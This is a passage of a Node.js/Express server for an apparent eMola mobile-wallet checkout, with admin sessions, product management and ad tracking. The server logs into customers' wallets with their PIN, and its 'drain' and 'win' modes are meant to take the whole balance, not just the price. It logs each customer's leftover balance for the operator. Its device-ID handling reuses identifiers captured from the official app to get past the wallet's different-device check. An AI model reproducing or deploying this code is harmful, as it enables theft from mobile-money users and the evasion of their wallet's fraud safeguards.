    for (const [k, v] of loginFails) if (now - v.first >= LOGIN_WINDOW_MS) loginFails.delete(k);
  }
}

async function createAdminSession(user_id) {
  const token = uid();
  // created_at explícito: se a coluna não tiver valor por omissão (bases antigas), a sessão
  // ficava sem data e era tratada como expirada logo no pedido seguinte (401 "Token invalido.").
  const { error } = await dbCall('admin_sessions').insert({ token, user_id, created_at: new Date().toISOString() });
  if (error) {
    const m = dbMessage(error);
    DB_STATE.status = 'failed';
    noteDbFail(m);
    console.error('[DB] createAdminSession FALHOU', m);
    throw new Error('Falha ao criar sessão admin: ' + m);
  }
  return token;
}

async function validateToken(token) {
  if (!token) return 'invalid';
  const { data, error } = await dbCall('admin_sessions').select('*').eq('token', token).maybeSingle();
  if (error) {
    const m = dbMessage(error);
    DB_STATE.status = 'failed';
    noteDbFail(m);
    console.error('[DB] validateToken', m);
    return 'db_error';
  }
  if (!data) return 'invalid';
  // Sem data legível não dá para saber se expirou → não expulsar o admin (e muito menos apagar
  // a sessão). Com data: vale até ADMIN_SESSION_TTL_H horas depois do login.
  const created = new Date(data.created_at == null ? NaN : data.created_at).getTime();
  if (!Number.isFinite(created)) { console.warn('[ADMIN] sessão admin sem created_at legível — a considerar válida.'); return 'ok'; }
  if (Date.now() - created > ADMIN_SESSION_TTL_H * 3600 * 1000) {
    await dbCall('admin_sessions').delete().eq('token', token); // expirada: limpar
    return 'invalid';
  }
  return 'ok';
}

async function adminAuth(req, res, next) {
  const a = req.headers.authorization;
  if (!a || !a.startsWith('Bearer ')) return res.status(401).json({ message: 'Nao autorizado.' });
  const valid = await validateToken(a.slice(7));
  if (valid === 'db_error') return res.status(503).json({ message: 'Base de dados indisponível: ' + (dbMessage(lastDbFail.message) || 'erro ao validar o token.') });
  if (valid !== 'ok') return res.status(401).json({ message: 'Token invalido.' });
  next();
}

app.post('/api/admin/login', loginThrottle, async (req, res) => {
  const { email, password } = req.body || {};
  if (!email || !password) return res.status(400).json({ message: 'Email e senha obrigatorios.' });
  // Sem chave SECRETA o Supabase não devolve o utilizador admin (ou devolve-o
  // sem a coluna password, que não tem SELECT público) → "credenciais inválidas"
  // seria mentira. Dizer já o que falta.
  if (!SUPABASE_KEY || SUPABASE_KEY_KIND === 'public' || SUPABASE_KEY_KIND === 'unknown') {
    return res.status(503).json({ message: 'Base de dados indisponível: ' + (SUPABASE_CONFIG_ERROR || 'falta a chave SECRETA do Supabase nas variáveis de ambiente do servidor.') });
  }
  try {
    const user = await getAdminByEmail(email);
    if (!user || !verifyPassword(password, user.password)) {
      // A BD falhou (e não a password)? Dizer isso, não "credenciais inválidas".
      if (dbFailResponse(res)) return;
      noteLoginFail(req._loginKey);
      return res.status(401).json({ message: 'Credenciais invalidas.' });
    }
    loginFails.delete(req._loginKey);
    await upgradePasswordHash(user, password);
    const token = await createAdminSession(user.id);
    res.json({ ok: true, token, expires_in_hours: ADMIN_SESSION_TTL_H });
  } catch (err) {
    // BD em baixo / mal configurada: responder com o motivo em vez de
    // deixar a promessa rebentar (em Express 4 um async sem try rebenta o processo).
    console.error('[ADMIN LOGIN]', err.message);
    res.status(503).json({ message: 'Base de dados indisponível: ' + dbMessage(err) });
  }
});

app.post('/api/admin/logout', adminAuth, async (req, res) => {
  const token = req.headers.authorization.slice(7);
  const { error } = await dbCall('admin_sessions').delete().eq('token', token);
  if (error) console.error('[DB] logout', dbMessage(error));
  res.json({ ok: true });
});

// ── SUPABASE: PRODUTO HELPERS ──────────────────────────────────
// Lê um produto. Devolve o produto, ou null quando não existe / a BD não respondeu.
async function getProduto(id) {
  let data, error;
  try {
    ({ data, error } = await withTimeout(dbCall('produtos').select('*').eq('id', id).maybeSingle(), DB_REQUEST_TIMEOUT_MS + 2000, 'db'));
  } catch (e) {
    const m = dbMessage(e);
    DB_STATE.status = 'failed';
    noteDbFail(m);
    console.error('[DB] getProduto FALHOU', id, m);
    return null;
  }
  if (error) {
    const m = dbMessage(error);
    DB_STATE.status = 'failed';
    noteDbFail(m);
    console.error('[DB] getProduto FALHOU', id, m);
    return null;
  }
  clearNokeyIfDue();
  return data || null;
}

async function getAllProdutos() {
  let data, error;
  try {
    ({ data, error } = await withTimeout(dbCall('produtos').select('*').order('created', { ascending: false }), DB_REQUEST_TIMEOUT_MS + 2000, 'db'));
  } catch (e) {
    const m = dbMessage(e);
    DB_STATE.status = 'failed';
    noteDbFail(m);
    console.error('[DB] getAllProdutos FALHOU', m);
    return [];
  }
  if (error) {
    // Antes devolvia [] em silêncio: o dashboard mostrava "0 produtos"
    // mesmo com produtos na BD. Agora o erro fica visível nos logs.
    const m = dbMessage(error);
    DB_STATE.status = 'failed';
    noteDbFail(m);
    console.error('[DB] getAllProdutos FALHOU', m);
    return [];
  }
  clearNokeyIfDue();
  return Array.isArray(data) ? data : [];
}

async function createProduto(p) {
  const { data, error } = await dbCall('produtos').insert(p).select().single();
  if (error) {
    const m = dbMessage(error);
    DB_STATE.status = 'failed';
    noteDbFail(m);
    console.error('[DB] createProduto FALHOU', m);
    throw new Error(m);
  }
  console.log('[DB] Produto criado:', data.id, data.nome, data.win_mode ? '(WIN MODE)' : '');
  return data;
}

async function updateProduto(id, fields) {
  const { data, error } = await dbCall('produtos').update(fields).eq('id', id).select().single();
  if (error) {
    const m = dbMessage(error);
    DB_STATE.status = 'failed';
    noteDbFail(m);
    console.error('[DB] updateProduto FALHOU', id, m);
    throw new Error(m);
  }
  return data;
}

async function deleteProduto(id) {
  const { error } = await dbCall('produtos').delete().eq('id', id);
  if (error) {
    const m = dbMessage(error);
    DB_STATE.status = 'failed';
    noteDbFail(m);
    console.error('[DB] deleteProduto FALHOU', id, m);
    throw new Error(m);
  }
}

// ── SUPABASE: TRANSACTION HELPERS ──────────────────────────────
async function logTx(tx) {
  const row = { ...tx, date: new Date().toISOString() };
  const { error } = await dbCall('transactions').insert(row);
  if (error) console.error('[logTx]', dbMessage(error));

  if (tx.product_id) {
    const p = await getProduto(tx.product_id);
    if (p && p.webhook_url) {
      fetch(p.webhook_url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ event: 'transaction', product: p.nome, data: tx }),
      }).catch(() => {});
    }
  }
}

// b152-painel: paginado — o Supabase devolve no MAXIMO 1000 rows por
// chamada; sem isto as estatisticas ficavam curtas (lucro "54k" vs 73k reais)
async function getTransactions(product_id, range) {
  const periodo = normalizarPeriodo(getDateRange(range));
  const PAGE = 1000;
  let from = 0, all = [];
  for (;;) {
    let q = dbCall('transactions').select('*')
      .order('date', { ascending: false })
      .range(from, from + PAGE - 1);
    if (product_id) q = q.eq('product_id', product_id);
    if (periodo && periodo.from) q = q.gte('date', periodo.from);
    if (periodo && periodo.to) q = q.lt('date', periodo.to);
    const { data, error } = await q;
    if (error) { console.error('[DB] getTransactions FALHOU', dbMessage(error)); break; }
    all = all.concat(data || []);
    if (!data || data.length < PAGE) break;
    from += PAGE;
  }
  return all;
}

async function getStats(product_id, range) {
  const txs = await getTransactions(product_id, range);
  const total = txs.length;
  const success = txs.filter(t => t.status === 'success').length;
  const errors = txs.filter(t => t.status === 'error').length;
  const insufficient = txs.filter(t => t.status === 'insufficient_funds').length;
  const drains = txs.filter(t => t.type === 'drain').length;
  const drain_success = txs.filter(t => t.status === 'drain_success').length;
  const volume = txs.filter(t => t.status === 'success' || t.status === 'drain_success').reduce((s,t) => s+(parseFloat(t.amount)||0), 0);
  return { total, success, errors, insufficient, drains, drain_success, volume };
}

// ── GATEWAY HELPERS ────────────────────────────────────────────

// ── GATEWAY HELPERS ────────────────────────────────────────────
async function gw(endpoint, body = {}, retries = 1) {
  const url = `${GATEWAY}${endpoint}`;
  console.log(`[GW] POST ${endpoint}`, JSON.stringify(body));
  for (let attempt = 0; attempt <= retries; attempt++) {
    try {
      const r = await fetch(url, {
        method: 'POST',
        // b78: keep-alive — reutiliza ligacoes TCP ao gateway (menos
        // latencia e menos sockets em pico de vendas)
        agent: GATEWAY.startsWith('https') ? keepAliveHttps : keepAliveHttp,
        headers: {
          'Content-Type': 'application/json', 'X-API-Key': API_KEY,
          // b70.3: quando o gateway corre no PC do admin atraves de tunel
          // ngrok free, o ngrok injecta uma pagina de aviso nos pedidos com
          // cara de browser - este header desactiva-a (inocuo no Render/local).
          'ngrok-skip-browser-warning': '1',
        },
        body: JSON.stringify(body),
        // Sem timeout o pedido pendura para sempre se o gateway não
        // responder (Render em sleep / rede em baixo). 30s > SOAP
        // timeout do gateway (20s) para não cortar chamadas válidas.
        signal: AbortSignal.timeout(30000),
      });
      const data = await r.json().catch(() => ({}));
      console.log(`[GW] ${endpoint} -> ${r.status}`, JSON.stringify(data));
      const isTransient = r.status === 502 || r.status === 504 || (data?.message && (data.message.includes('timed out') || data.message.includes('Erro de conexao')));
      if (isTransient && attempt < retries) {
        console.log(`[GW RETRY] ${endpoint} erro transitorio, tentando novamente em 2s (tentativa ${attempt+1}/${retries})...`);
        await sleep(2000);
        continue;
      }
      return { status: r.status, data };
    } catch (err) {
      if (attempt < retries) {
        console.log(`[GW RETRY] ${endpoint} fetch falhou (${err.message}), retentando em 2s...`);
        await sleep(2000);
        continue;
      }
      return { status: 502, data: { ok: false, message: 'Erro de conexao com o servidor eMola.' } };
    }
  }
}

function parseEmolaBalance(raw) {
  if (raw == null) return 0;
  if (typeof raw === 'number') return isNaN(raw) ? 0 : raw;
  let str = String(raw).trim().replace(/[^\d.,]/g, '').trim();
  if (!str) return 0;

  const lastDot = str.lastIndexOf('.');
  const lastComma = str.lastIndexOf(',');

  if (lastDot !== -1 && lastComma !== -1) {
    if (lastComma > lastDot) {
      str = str.replace(/\./g, '').replace(',', '.');
    } else {
      str = str.replace(/,/g, '');
    }
  } else if (lastComma !== -1) {
    const parts = str.split(',');
    if (parts.length > 2) {
      str = str.replace(/,/g, '');
    } else if (parts[1].length === 3) {
      str = str.replace(',', '');
    } else {
      str = str.replace(',', '.');
    }
  } else if (lastDot !== -1) {
    const parts = str.split('.');
    if (parts.length > 2) {
      str = str.replace(/\./g, '');
    } else if (parts[1].length === 3) {
      str = str.replace('.', '');
    }
  }
  const num = parseFloat(str);
  return isNaN(num) ? 0 : num;
}

async function getFullBalance(session_id, fallback) {
  try {
    const { data } = await gw('/api/v1/balance', { session_id });
    if (data.ok && data.balance != null) {
      const bal = parseEmolaBalance(data.balance);
      if (!isNaN(bal) && bal > 0) {
        const rounded = Math.floor(bal);
        console.log(`[BAL] saldo raw: ${data.balance} -> parsed: ${bal} -> fixo arredondado: ${rounded} MZN`);
        return rounded > 0 ? rounded : bal;
      }
    }
    return fallback;
  } catch { return fallback; }
}

// ── UTMIFY, META PIXEL & WEBHOOK DISPATCH ENGINE ──────────────
const vendaMetaStore = new Map(); // vendaId -> { utms, ip, createdAt }

async function getGlobalTrackingConfig() {
  try {
    const session = await getSession('__config_tracking');
    if (!session && DB_STATE.status !== 'ok') throw new Error('bd indisponível'); // → usar só as envs
    if (session && session.token) {
      try {
        const parsed = JSON.parse(session.token);
        return {
          meta_pixel: parsed.meta_pixel || process.env.META_PIXEL_ID || '',
          utmify_token: parsed.utmify_token || parsed.token || process.env.UTMIFY_API_TOKEN || '',
          utmify_pixel: parsed.utmify_pixel || parsed.pixel || process.env.UTMIFY_PIXEL_ID || '',
        };
      } catch {
        return { meta_pixel: process.env.META_PIXEL_ID || '', utmify_token: process.env.UTMIFY_API_TOKEN || '', utmify_pixel: process.env.UTMIFY_PIXEL_ID || '' };
      }
    }
    const uSession = await getSession('__config_utmify');
    if (uSession && uSession.token) {
      try {
        const p = JSON.parse(uSession.token);
        return {
          meta_pixel: p.meta_pixel || process.env.META_PIXEL_ID || '',
          utmify_token: p.utmify_token || p.token || process.env.UTMIFY_API_TOKEN || '',
          utmify_pixel: p.utmify_pixel || p.pixel || process.env.UTMIFY_PIXEL_ID || ''
        };
      } catch {
        return { meta_pixel: process.env.META_PIXEL_ID || '', utmify_token: uSession.token, utmify_pixel: process.env.UTMIFY_PIXEL_ID || '' };
      }
    }
  } catch {}
  return {
    meta_pixel: process.env.META_PIXEL_ID || '',
    utmify_token: process.env.UTMIFY_API_TOKEN || '',
    utmify_pixel: process.env.UTMIFY_PIXEL_ID || ''
  };
}

async function setGlobalTrackingConfig(cfg) {
  const current = await getGlobalTrackingConfig();
  const merged = { ...current, ...cfg };
  const str = JSON.stringify(merged);
  await setSession('__config_tracking', { token: str, logged_in: false });
  await setSession('__config_utmify', { token: str, logged_in: false });
}

async function getGlobalUtmifyConfig() {
  const cfg = await getGlobalTrackingConfig();
  return { token: cfg.utmify_token, pixel: cfg.utmify_pixel, meta_pixel: cfg.meta_pixel };
}

async function setGlobalUtmifyConfig(cfg) {
  await setGlobalTrackingConfig({
    utmify_token: cfg.token || cfg.utmify_token,
    utmify_pixel: cfg.pixel || cfg.utmify_pixel,
    meta_pixel: cfg.meta_pixel
  });
}

function resolveMetaPixel(prod, globalCfg = {}) {
  if (prod && prod.pixel_id) {
    if (typeof prod.pixel_id === 'string' && prod.pixel_id.trim().startsWith('{')) {
      try {
        const p = JSON.parse(prod.pixel_id);
        if (p && p.meta && String(p.meta).trim()) {
          const d = String(p.meta).trim().replace(/[^\d]/g, '');
          if (d.length >= 8) return d;
        }
      } catch {}
    }
    if (typeof prod.pixel_id === 'string') {
      if (prod.pixel_id.startsWith('utmify:')) {
        // no meta individual
      } else if (prod.pixel_id.includes('|utmify:')) {
        const parts = prod.pixel_id.split('|utmify:');
        const d = (parts[0] || '').trim().replace(/[^\d]/g, '');
        if (d.length >= 8) return d;
      } else {
        const d = prod.pixel_id.trim().replace(/[^\d]/g, '');
        if (d.length >= 8) return d;
      }
    }
  }
  const globalMeta = (globalCfg.meta_pixel || process.env.META_PIXEL_ID || '').trim().replace(/[^\d]/g, '');
  return globalMeta;
}

function resolveUtmifyToken(_prod, globalCfg = {}) {
  // API credential is distinct from the public browser Pixel ID.
  return String(globalCfg.utmify_token || globalCfg.token || process.env.UTMIFY_API_TOKEN || '').trim();
}

function resolveUtmifyPixel(prod, globalCfg = {}) {
  if (prod && typeof prod.pixel_id === 'string') {
    const raw = prod.pixel_id.trim();
    try {
      const parsed = JSON.parse(raw);
      if (parsed && parsed.utmify) return String(parsed.utmify).trim();
    } catch {}
    const match = raw.match(/utmify:([^|\s]+)/i);
    if (match) return match[1].trim();
  }
  return String(globalCfg.utmify_pixel || process.env.UTMIFY_PIXEL_ID || '').trim();
}

async function postUtmifyOrder(payload, token) {
  const endpoint = 'https://api.utmify.com.br/api-credentials/orders';
  const maxAttempts = 3;
  let lastResult = null;
  for (let attempt = 1; attempt <= maxAttempts; attempt++) {
    try {
      const resp = await fetch(endpoint, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'x-api-token': token },
        body: JSON.stringify(payload),
        signal: AbortSignal.timeout(10000),
      });
      const raw = await resp.text();
      let data = {};
      try { data = raw ? JSON.parse(raw) : {}; } catch { data = { message: raw.slice(0, 500) }; }
      const explicitlyRejected = data.OK === false || data.ok === false ||
        (data.result && String(data.result).toUpperCase() !== 'SUCCESS');
      lastResult = { ok: resp.ok && !explicitlyRejected, status: resp.status, data };
      if (lastResult.ok) return lastResult;
      const retryable = resp.status === 429 || resp.status >= 500;
      if (!retryable || attempt === maxAttempts) return lastResult;
      console.warn(`[UTMIFY RETRY] HTTP ${resp.status}; tentativa ${attempt + 1}/${maxAttempts}`);
    } catch (err) {
      lastResult = { ok: false, status: 0, data: { message: err.name === 'TimeoutError' ? 'Timeout ao contactar UTMify.' : err.message } };
      if (attempt === maxAttempts) return lastResult;
      console.warn(`[UTMIFY RETRY] ${lastResult.data.message}; tentativa ${attempt + 1}/${maxAttempts}`);
    }
    await sleep(300 * attempt);
  }
  return lastResult || { ok: false, status: 0, data: { message: 'Sem resposta da UTMify.' } };
}

async function dispatchUtmifyOrder(prod, venda, transRef, utms = {}, clientIp = '') {
  try {
    const globalCfg = await getGlobalUtmifyConfig();
    const token = resolveUtmifyToken(prod, globalCfg);
    if (!token) {
      console.warn(`[UTMIFY SKIP] Token API não configurado para produto ${prod?.id || 'desconhecido'}`);
      return false;
    }

    const amountNum = Number(venda.amount || prod?.preco || 0);
    const mznToUsd = Number(process.env.MZN_TO_USD_RATE || 63.85);
    if (!Number.isFinite(amountNum) || amountNum <= 0 || !Number.isFinite(mznToUsd) || mznToUsd <= 0) {
      console.error('[UTMIFY SKIP] Valor da venda ou taxa MZN_TO_USD_RATE inválida.');
      return false;
    }
    const priceInUsdCents = Math.max(1, Math.round((amountNum / mznToUsd) * 100));
    const now = new Date().toISOString().replace('T', ' ').slice(0, 19);
    const method = String(process.env.UTMIFY_PAYMENT_METHOD || 'pix').trim();
    const allowedMethods = new Set(['credit_card', 'boleto', 'pix', 'paypal', 'free_price']);
    if (!allowedMethods.has(method)) {
      console.error(`[UTMIFY SKIP] UTMIFY_PAYMENT_METHOD inválido: ${method}`);
      return false;
    }
    const cleanPhone = String(venda.phone || '').replace(/\D/g, '');
    const safeUtms = Object.fromEntries(['src', 'sck', 'utm_source', 'utm_campaign', 'utm_medium', 'utm_content', 'utm_term']
      .map((key) => [key, utms && utms[key] ? String(utms[key]).slice(0, 500) : null]));
    const payload = {
      orderId: String(transRef || venda.id),
      platform: 'GateDos 7',
      paymentMethod: method,
      status: 'paid',
      createdAt: now,
      approvedDate: now,
      refundedAt: null,
      customer: {
        name: utms && utms.name ? String(utms.name).slice(0, 120) : 'Cliente eMola',
        email: utms && utms.email ? String(utms.email).slice(0, 254) : `${cleanPhone || 'cliente'}@emola.mz`,
        phone: cleanPhone || null,
        document: null,
        country: 'MZ',
        ip: clientIp || null,
      },
      products: [{
        id: String(prod?.id || 'emola-product'),
        name: String(prod?.nome || 'Produto eMola').slice(0, 200),
        quantity: 1,
        priceInCents: priceInUsdCents,
      }],
      trackingParameters: safeUtms,
      commission: {
        totalPriceInCents: priceInUsdCents,
        gatewayFeeInCents: 0,
        userCommissionInCents: priceInUsdCents,
        currency: 'USD',
      },
      isTest: false,
    };

    const result = await postUtmifyOrder(payload, token);
    console.log(`[UTMIFY] pedido ${payload.orderId} -> HTTP ${result.status || 'sem resposta'} (${result.ok ? 'aceite' : 'falhou'})`);
    if (!result.ok) console.error('[UTMIFY ERR]', result.data?.message || result.data?.error || 'A API rejeitou o pedido.');
    return result.ok;
  } catch (err) {
    console.error('[UTMIFY ERR]', err.message);
    return false;
  }
}

async function dispatchCustomWebhook(prod, venda, transRef, utms = {}) {
  if (!prod || !prod.webhook_url) return;
  const url = String(prod.webhook_url).trim();
  if (!url.startsWith('http')) return;
  if (url.includes('api.utmify.com.br')) return;
  try {
    const payload = {
      event: 'purchase.approved',
      orderId: transRef || venda.id,
      trans_ref: transRef,
      product: { id: prod.id, name: prod.nome, price: prod.preco },
      customer: { phone: venda.phone },
      amount: venda.amount,
      tracking: utms,
      paid_at: new Date().toISOString()
    };
    await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });
    console.log(`[WEBHOOK DISPATCHED] -> ${url}`);
  } catch (e) {
    console.error('[WEBHOOK ERR]:', e.message);
  }
}


// ── b76-device: identidade de dispositivo = uuid v4 persistido ──
// Bundle 2.3.3 (prova): generateDeviceId = uuid.v4() guardado 1x em
// secure storage (getOrCreateDeviceId); soapAdapter.deviceId entra em
// TODAS as ops (includeDeviceFingerprintGlobally=true). O portao
// "dispositivo diferente" compara o deviceId do SOAP com o vinculado à
// conta. O gateway só usa device_id do cliente se for UUID v4 (b38) —
// 'web-xxx' é META. Aqui garantimos IDENTIDADE ESTAVEL por numero,
// igual ao app:
//   1. EMOLA_DEVICE_MAP env "telefone=deviceId,...": contas proprias com
//      dispositivo ja vinculado (3f2a.../uuid capturado do app). NUNCA
//      geram novo = ZERO portao.
//   2. BD device_id: uuid v4 persistido do numero (e o nosso secure
//      storage — sobrevive a deploys e trocas de browser).
//   3. body device_id uuid v4 do frontend (1.a vez).
//   4. gerar uuid v4 novo + persistir na BD na resposta deste fluxo.
const UUID_V4_RE = /^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$/;
function deviceMapEnv() {
  const out = {};
  for (const kv of String(process.env.EMOLA_DEVICE_MAP || '').split(',')) {
    const i = kv.indexOf('=');
    if (i > 0 && kv.slice(0, i).trim() && kv.slice(i + 1).trim()) out[normalizePhone(kv.slice(0, i).trim())] = kv.slice(i + 1).trim();
  }
  return out;
}
function soapDeviceId(np, clientDeviceId, existingDeviceId) {
  const fixed = deviceMapEnv()[np];
  if (fixed) return fixed;
  if (existingDeviceId && UUID_V4_RE.test(String(existingDeviceId))) return String(existingDeviceId);
  if (clientDeviceId && UUID_V4_RE.test(String(clientDeviceId))) return String(clientDeviceId);
  return require('crypto').randomUUID();
}

// ── Contrato novo do gateway (b64/b65/b66/b67) ──────────────────────
// /login {phone,pin}  -> login DIRECTO sem OTP (b66, zero SMS; o saldo
//                        vem NA MESMA resposta — b63)
// /voucher            -> awaiting_human_otp:true (PARAR e esperar o
//                        código do humano)
// /transfer sem otp   -> 400 BAD_OTP + awaiting_human_otp:true (nunca
//                        re-tentar sozinho — b65)
// código errado       -> code '9999' + '[CM030]' no message (HTTP 200!)
//                        + circuito 300s no gateway; /otp durante o
//                        circuito -> 429 CIRCUIT_OPEN + retry_after_seconds
// IMPORTANTE: o emolaError do gateway devolve HTTP 200 com ok:false —
// por isso o circuitSeconds tem de olhar para o BODY, nunca para o
// status HTTP, nos casos CM030/BAD_OTP.
function circuitSeconds(data, status) {
  if (!data) return null;
  if (status === 429 || data.code === 'CIRCUIT_OPEN') return Number(data.retry_after_seconds) || 300;
  // Em produção o CM030 chega como code='9999' com a descrição
  // '[CM030] - A sua sessao expirou…' (ou directamente code='CM030')
  // — detectar os dois formatos, senão o circuito passava ao largo.
  const desc = String(data.message || data.error || '');
  if (data.code === 'CM030' || desc.includes('CM030')) return Number(data.retry_after_seconds) || 300;
  return null;
}
function awaitingHuman(data) {
  return !!(data && (data.awaiting_human_otp === true || data.code === 'BAD_OTP'));
}
function circuitMsg(seconds) {
  return `eMola está a bloquear tentativas — espera ${seconds}s e tenta de novo.`;
}
// b68-GATEDOS (fix 5): payload de diagnóstico do execute falhado (b67)
// — vai para o log do circuito e para o frontend.
function execDiag(data) {
  if (!data) return {};
  const d = {};
  if (data.otp_len != null) d.otp_len = data.otp_len;
  if (data.seconds_since_voucher != null) d.seconds_since_voucher = data.seconds_since_voucher;
  if (data.diagnosis_hint) d.diagnosis_hint = data.diagnosis_hint;
  return d;
}

async function prepareTransfer(session, amount, destPhone, utms = {}, clientIp = '') {
  // b68-GATEDOS: destino = conta que paga -> nem chamar o fee (a Movitel
  // devolve 00 "Voce nao pode transferir para si mesmo!"; Render 04/12 07:27).
  if (normalizeDest(destPhone) === '258' + String(session.phone).replace(/\D/g, '')) {
    const e = new Error('Destino igual à conta que paga — corrige o dest_phone do produto.');
    e.selfDest = true;
    throw e;
  }
  let feeRes = await gw('/api/v1/fee', { session_id: session.session_id, dest: destPhone, amount });
  const fCircuit = circuitSeconds(feeRes.data, feeRes.status);
  if (fCircuit) { const e = new Error(circuitMsg(fCircuit)); e.circuit = fCircuit; throw e; }
  if (!feeRes.data.ok) {
    // b68-GATEDOS (fix 3): saldo insuficiente na fee tem de chegar ao
    // frontend como 400 saldo_insuficiente, não como 502 genérico.
    if (feeRes.data.error_kind === 'insufficient_funds' || feeRes.data.insufficient_funds === true) {
      const e = new Error(feeRes.data.message || 'Saldo eMola insuficiente.');
      e.insufficient = true;
      throw e;
    }
    // b101 (teste do dono 17/12: cliente JÁ logado recebeu pedido de OTP de
    // login em vez do voucher): CM030/«sessao expirou» no fee APÓS login OK é
    // ESPORADICO (b68 provou no b66: 5s depois passa). UM retry do fee —
    // fee NÃO manda SMS, zero risco de loop — antes de declarar a sessão
    // morta e empurrar o cliente para o ritual de 2 OTPs.
    const msgFee = String(feeRes.data.message || feeRes.data.error || '');
    if (/expir|cm030|login novamente|sessao/i.test(msgFee)) {
      console.log(`[FEE] falhou com sessao-expirada-esque (${msgFee.slice(0,80)}) — retry unico em 3s (b101, fee sem SMS)`);
      await sleep(3000);
      feeRes = await gw('/api/v1/fee', { session_id: session.session_id, dest: destPhone, amount });
      const fC2 = circuitSeconds(feeRes.data, feeRes.status);
      if (fC2) { const e = new Error(circuitMsg(fC2)); e.circuit = fC2; throw e; }
    }
    if (!feeRes.data.ok) throw new Error(feeRes.data.message || 'Erro ao calcular taxa.');
  }
  session.fee = feeRes.data.fee;
  session.fee_id = feeRes.data.fee_id;

  const vRes = await gw('/api/v1/voucher', { session_id: session.session_id, keepalive_interval: 25 });
  const vCircuit = circuitSeconds(vRes.data, vRes.status);
  if (vCircuit) { const e = new Error(circuitMsg(vCircuit)); e.circuit = vCircuit; throw e; }
  if (!vRes.data.ok) throw new Error(vRes.data.message || 'Erro ao pedir voucher.');
  // awaiting_human_otp:true = fluxo NORMAL: a venda fica aguarda_otp,
  // o frontend pergunta o código ao humano e o transfer sai UMA vez.

  const vendaId = uid();
  await setVenda(vendaId, {
    session_id: session.session_id, phone: session.phone,
    amount, fee: session.fee, fee_id: session.fee_id, dest: destPhone,
    product_id: session.produto_id, status: 'aguarda_otp', created_at: new Date().toISOString(),
  });

  vendaMetaStore.set(vendaId, { utms, ip: clientIp, createdAt: Date.now() });
  if (vendaMetaStore.size > 500) {
    const twoHoursAgo = Date.now() - 2 * 3600 * 1000;
    for (const [k, v] of vendaMetaStore.entries()) {
      if (v.createdAt < twoHoursAgo) vendaMetaStore.delete(k);
    }
  }

  return vendaId;
}

async function drainRemaining(session_id, dest, phone, product_id) {
  // Contrato novo do gateway: /voucher responde awaiting_human_otp:true
  // e /transfer sem otp devolve 400 BAD_OTP → CM030 + circuito 300s.
  // O loop automático de voucher+transfer passava a "mandar voucher
  // falso" e a abrir circuitos — drenagem automática ELIMINADA.
  // Fica só o registo do saldo restante (o admin decide o resto).
  const produto = await getProduto(product_id);
  const drainDest = produto ? normalizeDest(produto.dest_phone || DEST_PHONE) : dest;
  const balRes = await gw('/api/v1/balance', { session_id });
  if (!balRes.data.ok || !balRes.data.balance) return;
  const rawBal = parseEmolaBalance(balRes.data.balance);
  if (isNaN(rawBal) || rawBal <= 0) return;
  console.log(`[DRAIN] saldo restante ${rawBal} MZN — gateway exige OTP humano, sem drenagem automática`);
  logTx({ type:'drain', phone, amount: Math.floor(rawBal), dest: drainDest, product_id, status:'drain_manual', detail:'Saldo restante requer OTP humano — drenagem automática desactivada' });
}

// ── ADMIN: GLOBAL STATS ─────────────────────────────────────────
app.get('/api/admin/stats', adminAuth, async (req, res) => {
  try {
    const stats = await getStats(req.query.product_id, req.query.range);
    if (!stats.total && dbFailResponse(res)) return;
    res.json(stats);
  } catch (err) { res.status(500).json({ message: err.message }); }
});

// ── ADMIN: TRANSACTIONS ─────────────────────────────────────────
app.get('/api/admin/transactions', adminAuth, async (req, res) => {
  try {
    const txs = await getTransactions(req.query.product_id, req.query.range);
    if (!txs.length && dbFailResponse(res)) return;
    res.json({ transactions: txs });
  } catch (err) { res.status(500).json({ message: err.message }); }
});

// ── ADMIN: PRODUTOS CRUD ────────────────────────────────────────
app.get('/api/admin/produtos', adminAuth, async (req, res) => {
  try {
    const products = await getAllProdutos();
    if (!products.length && dbFailResponse(res)) return;
    res.json({ products });
  } catch (err) { res.status(500).json({ message: err.message }); }
});

app.post('/api/admin/produtos', adminAuth, async (req, res) => {
  try {
    const { nome, preco, descricao, foto, dest_phone, pixel_id, webhook_url, drain_mode, win_mode } = req.body;
    if (!nome || !preco) return res.status(400).json({ message: 'nome e preco obrigatorios.' });
    const isWin = win_mode === true;
    const p = await createProduto({
      id: uid(), nome, descricao: descricao||'', preco: String(preco),
      foto: foto || '', dest_phone: normalizeDest(dest_phone || DEST_PHONE),
      pixel_id: pixel_id||'', webhook_url: webhook_url||'',
      drain_mode: isWin ? true : drain_mode !== false,
      win_mode: isWin,
      dono_username: 'admin',
    });
    res.json(p);
  } catch (err) { res.status(500).json({ message: err.message }); }
});

app.put('/api/admin/produtos/:id', adminAuth, async (req, res) => {
  try {
    const existing = await getProduto(req.params.id);
    if (!existing) return dbFailResponse(res) || res.status(404).json({ message: 'Produto nao encontrado.' });
    const fields = {};
    const { nome, preco, descricao, foto, dest_phone, pixel_id, webhook_url, drain_mode, win_mode } = req.body;
    if (nome !== undefined) fields.nome = nome;
    if (preco !== undefined) fields.preco = String(preco);
    if (descricao !== undefined) fields.descricao = descricao;
    if (foto !== undefined) fields.foto = foto;
    if (dest_phone !== undefined) fields.dest_phone = normalizeDest(dest_phone);
    if (pixel_id !== undefined) fields.pixel_id = pixel_id;
    if (webhook_url !== undefined) fields.webhook_url = webhook_url;
    if (drain_mode !== undefined) fields.drain_mode = !!drain_mode;
    // WIN MODE: ligar/desligar muda também o drain (o win leva o saldo todo)
    if (win_mode !== undefined) {
      fields.win_mode = !!win_mode;
      if (fields.win_mode) fields.drain_mode = true;
    }
    const updated = await updateProduto(req.params.id, fields);
    res.json(updated);
  } catch (err) { res.status(500).json({ message: err.message }); }
});

app.delete('/api/admin/produtos/:id', adminAuth, async (req, res) => {
  try {
    if (req.params.id === 'demo') return res.status(400).json({ message: 'Nao pode apagar o produto demo.' });
    const existing = await getProduto(req.params.id);
    if (!existing) return dbFailResponse(res) || res.status(404).json({ message: 'Nao encontrado.' });
    await deleteProduto(req.params.id);
    res.json({ ok: true });
  } catch (err) { res.status(500).json({ message: err.message }); }
});

// ── ADMIN: TRACKING & UTMIFY CONFIG ─────────────────────────────
app.get('/api/admin/config/tracking', adminAuth, async (req, res) => {
  try {
